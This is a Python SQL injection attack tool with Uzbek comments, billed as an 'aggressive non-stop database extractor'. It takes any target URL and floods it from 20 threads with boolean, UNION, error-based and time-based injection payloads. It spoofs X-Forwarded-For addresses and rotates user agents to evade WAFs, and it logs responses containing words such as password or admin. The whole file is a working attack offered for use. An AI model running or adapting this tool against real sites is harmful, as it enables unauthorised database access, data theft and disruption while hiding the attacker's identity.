import requests
import random
import time
import sys
import concurrent.futures
from colorama import Fore, Style, init

init(autoreset=True)

class EmmaUltraAgressor:
    def __init__(self, target_url):
        self.target = target_url
        self.output_file = "results.txt"
        self.threads = 20  # Agressivlikni oshirish uchun 20 ta potok
        self.is_running = True
        
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 16_5 like Mac OS X) AppleWebKit/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
            "Mozilla/5.0 (Windows NT 10.0; rv:115.0) Gecko/20100101 Firefox/115.0"
        ]

    def banner(self):
        print(Fore.MAGENTA + Style.BRIGHT + "="*65)
        print(Fore.CYAN + Style.BRIGHT + "   15th APRIL Emma Watson's Birthday 💫❤ - ULTIMATE EDITION")
        print(Fore.RED + Style.BRIGHT + "        [ AGGRESSIVE NON-STOP DATABASE EXTRACTOR ]")
        print(Fore.YELLOW + "      To'xtatish uchun Ctrl+C tugmasini bosing!")
        print(Fore.MAGENTA + "="*65)

    def get_headers(self):
        # Anonimlikni oshirish uchun soxta IP va User-Agent
        fake_ip = f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        return {
            "User-Agent": random.choice(self.user_agents),
            "X-Forwarded-For": fake_ip,
            "Client-IP": fake_ip,
            "Accept": "text/html,application/xhtml+xml,xml;q=0.9,*/*;q=0.8"
        }

    def log_success(self, payload, data):
        with open(self.output_file, "a", encoding="utf-8") as f:
            f.write(f"\n[!] TIME: {time.ctime()}\n[!] PAYLOAD: {payload}\n[!] RESULT: {data}\n" + "="*50)

    def attack_cycle(self, payload):
        if not self.is_running:
            return
        
        try:
            # URL formatini tekshirish
            separator = "&" if "?" in self.target else "?"
            full_url = f"{self.target}{payload}" if self.target.endswith('=') else f"{self.target}{separator}id={payload}"
            
            response = requests.get(
                full_url, 
                headers=self.get_headers(), 
                timeout=7,
                allow_redirects=True
            )

            # Bazaga oid kalit so'zlarni qidirish (Agressiv filtr)
            keywords = ["sql", "mysql", "error", "syntax", "database", "admin", "password", "email", "user", "root"]
            content = response.text.lower()
            
            if any(key in content for key in keywords):
                print(Fore.GREEN + f"[+] POTENTSIAL ZAIFLIK: {payload[:40]}...")
                # Faqat bazaga oid qismini qidirib topish
                self.log_success(payload, response.text[:1500])
        except Exception:
            pass

    def start_infinite_attack(self):
        # Eng kuchli va xilma-xil SQL payloadlar
        payload_templates = [
            "' OR 1=1--", "' UNION SELECT 1,2,3,4,5--", 
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(database(),0x7e,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
            "' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--",
            "' AND 1=(SELECT COUNT(*) FROM users WHERE username LIKE '%admin%')--",
            "\" OR \"a\"=\"a", "' OR '1'='1' #", "admin'--", "') OR ('1'='1'--",
            "'; WAITFOR DELAY '0:0:5'--", "') OR SLEEP(5)--"
        ]

        print(Fore.YELLOW + f"[*] Hujum {self.threads} ta potokda cheksiz rejimda ishlamoqda...")
        
        try:
            while self.is_running:
                # Payloadlarni tasodifiy tartibda yuborish (WAF'ni aldash uchun)
                current_payloads = [random.choice(payload_templates) + str(random.randint(1,999)) for _ in range(50)]
                
                with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as executor:
                    executor.map(self.attack_cycle, current_payloads)
                
                print(Fore.BLUE + f"[*] {time.strftime('%H:%M:%S')} - Navbatdagi agressiv sikl yakunlandi. Davom etmoqda...")
        except KeyboardInterrupt:
            self.is_running = False
            print(Fore.RED + "\n[!] Foydalanuvchi tomonidan to'xtatildi.")

if __name__ == "__main__":
    url = input(Fore.WHITE + "Maqsadli URL: ")
    if url:
        attacker = EmmaUltraAgressor(url)
        attacker.banner()
        attacker.start_infinite_attack()
